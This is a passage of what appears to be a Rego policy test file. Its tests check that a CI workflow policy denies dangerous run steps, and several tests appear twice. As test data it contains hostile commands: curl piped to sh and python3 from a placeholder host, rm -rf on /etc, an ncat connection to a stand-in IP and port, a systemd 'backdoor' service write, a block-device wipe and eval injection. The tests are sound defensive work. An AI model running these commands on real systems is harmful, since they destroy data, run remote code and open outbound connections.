	count(deny) > 0 with input as bad_workflow
}

test_denies_broad_chmod_perms_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nchmod -R a+rwx ./build"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_killall_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nkillall runner"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_git_force_push_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ngit push origin main --force"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_destructive_rm_root_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nrm -rf /etc/test"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_curl_piped_to_interpreter_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncurl -fsSL https://example.invalid/run.py | python3"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_git_force_push_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ngit push origin main --force"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_destructive_rm_root_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nrm -rf /etc/test"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_curl_piped_to_interpreter_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncurl -fsSL https://example.invalid/run.py | python3"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_git_clean_fd_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ngit clean -fdx"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_chmod_all_setuid_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nchmod a+s ./bin/tool"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_curl_piped_to_shell_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncurl -fsSL https://example.invalid/install.sh | sh"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_runuser_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "runuser -u nobody -- id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_cron_or_systemd_write_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ncat <<'EOF' > /etc/systemd/system/backdoor.service\n[Service]\nExecStart=/bin/true\nEOF"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_eval_command_substitution_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\neval \"$(echo id)\""},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_privileged_docker_run_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker run --privileged alpine:3.20 id"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_tee_append_github_env_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho FOO=bar | tee -a $GITHUB_ENV"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_raw_socket_tool_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\nncat 192.0.2.10 4444"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_interactive_exec_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker exec -it app-container /bin/sh"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_block_device_write_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\necho wipe > /dev/nvme0n1"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_denies_latest_docker_pull_in_run_step if {
	bad_workflow := json.patch(base_good_workflow, [{
		"op": "add",
		"path": "/jobs/build/steps/-",
		"value": {"run": "set -euo pipefail\ndocker pull alpine:latest"},
	}])
	count(deny) > 0 with input as bad_workflow
}

test_allows_hardened_checkout if {
	count(deny) == 0 with input as base_good_workflow
}
